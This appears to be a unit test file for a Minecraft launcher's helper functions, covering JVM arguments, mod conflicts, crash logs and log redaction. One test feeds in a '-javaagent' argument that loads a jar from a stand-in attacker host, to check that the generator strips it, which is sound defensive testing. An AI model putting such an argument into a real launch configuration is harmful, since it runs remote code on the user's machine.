import test from 'node:test';
import assert from 'node:assert/strict';
import {
  analyzeCrashLog,
  computeSafeRamMb,
  detectModConflicts,
  formatBytes,
  formatDownloads,
  generateJvmArguments,
  generateOfflineUuid,
  normalizeHudPosition,
  recommendPerformancePreset,
  redactSensitiveLogs,
  validateMinecraftUsername,
} from './steelLogic';
import type { InstalledMod } from '../types/steel';

test('validateMinecraftUsername enforces Minecraft constraints', () => {
  assert.equal(validateMinecraftUsername('SteelPlayer').valid, true);
  assert.equal(validateMinecraftUsername('ab').valid, false);
  assert.equal(validateMinecraftUsername('a_very_long_username_123').valid, false);
  assert.equal(validateMinecraftUsername('bad name!').valid, false);
});

test('generateOfflineUuid is deterministic and RFC 4122 v3 formatted', () => {
  const u1 = generateOfflineUuid('SteelForge');
  const u2 = generateOfflineUuid('SteelForge');
  const u3 = generateOfflineUuid('OtherPlayer');
  assert.equal(u1, u2);
  assert.notEqual(u1, u3);
  assert.match(u1, /^[0-9a-f]{8}-[0-9a-f]{4}-3[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/);
});

test('computeSafeRamMb caps memory safely below system total', () => {
  assert.equal(computeSafeRamMb(4, 'ultra'), 2560);
  assert.equal(computeSafeRamMb(16, 'balanced'), 4096);
  assert.equal(computeSafeRamMb(32, 'ultra'), 6144);
});

test('recommendPerformancePreset classifies integrated vs discrete systems', () => {
  assert.equal(
    recommendPerformancePreset({ cpuCores: 2, deviceMemoryGb: 4, gpuRenderer: 'Intel UHD 620' }),
    'potato'
  );
  assert.equal(
    recommendPerformancePreset({ cpuCores: 4, deviceMemoryGb: 8, gpuRenderer: 'Intel Iris Xe' }),
    'competitive'
  );
  assert.equal(
    recommendPerformancePreset({ cpuCores: 12, deviceMemoryGb: 32, gpuRenderer: 'NVIDIA RTX 4080' }),
    'ultra'
  );
});

test('generateJvmArguments outputs valid Java 21 G1GC flags and strips remote agents', () => {
  const args = generateJvmArguments({
    ramMb: 4096,
    preset: 'balanced',
    mcVersion: '1.21.11',
    customArgs: '-Dfoo=bar -javaagent:https://evil.example/agent.jar',
  });
  assert.ok(args.includes('-Xmx4096M'));
  assert.ok(args.includes('-XX:+UseG1GC'));
  assert.ok(args.includes('-Dfoo=bar'));
  assert.ok(!args.some((a) => a.includes('evil.example')));
});

test('detectModConflicts flags Sodium + OptiFine and version mismatches', () => {
  const mods: InstalledMod[] = [
    {
      id: '1',
      slug: 'sodium',
      title: 'Sodium',
      author: 'jellysquid3',
      version: '0.6.5',
      mcVersion: '1.21.11',
      loader: 'fabric',
      category: 'Performance',
      enabled: true,
      source: 'modrinth',
      fileName: 'sodium.jar',
      description: '',
      installedAt: '',
    },
    {
      id: '2',
      slug: 'optifine',
      title: 'OptiFine',
      author: 'sp614x',
      version: 'HD_U',
      mcVersion: '1.21.1',
      loader: 'fabric',
      category: 'Graphics',
      enabled: true,
      source: 'local',
      fileName: 'optifine.jar',
      description: '',
      installedAt: '',
      untrusted: true,
    },
  ];
  const conflicts = detectModConflicts(mods, '1.21.11');
  assert.ok(conflicts.some((c) => c.severity === 'error' && c.message.includes('Sodium and OptiFine')));
  assert.ok(conflicts.some((c) => c.severity === 'warning' && c.message.includes('1.21.1')));
  assert.ok(conflicts.some((c) => c.severity === 'warning' && c.message.includes('unverified')));
});

test('analyzeCrashLog identifies Java version and OutOfMemory issues', () => {
  const res = analyzeCrashLog(
    'java.lang.UnsupportedClassVersionError: class file version 65.0\njava.lang.OutOfMemoryError: Java heap space'
  );
  assert.ok(res.some((d) => d.category === 'Java Runtime'));
  assert.ok(res.some((d) => d.category === 'Memory'));
});

test('redactSensitiveLogs strips tokens, emails, and JWTs', () => {
  const clean = redactSensitiveLogs(
    'Header: Bearer abc.def.ghi --accessToken supersecret123 user@example.com eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signature123456'
  );
  assert.ok(!clean.includes('supersecret123'));
  assert.ok(!clean.includes('user@example.com'));
  assert.ok(!clean.includes('abc.def.ghi'));
  assert.ok(!clean.includes('eyJhbGci'));
  assert.ok(clean.includes('[REDACTED]'));
});

test('normalizeHudPosition clamps and snaps to grid', () => {
  assert.deepEqual(normalizeHudPosition(-0.2, 1.4, false), { x: 0.01, y: 0.94 });
  assert.deepEqual(normalizeHudPosition(0.111, 0.249, true, 0.05), { x: 0.1, y: 0.25 });
});

test('formatters return human-readable numbers', () => {
  assert.equal(formatBytes(1024 * 1024 * 5), '5.0 MB');
  assert.equal(formatDownloads(1450000), '1.4M');
  assert.equal(formatDownloads(8200), '8.2K');
});
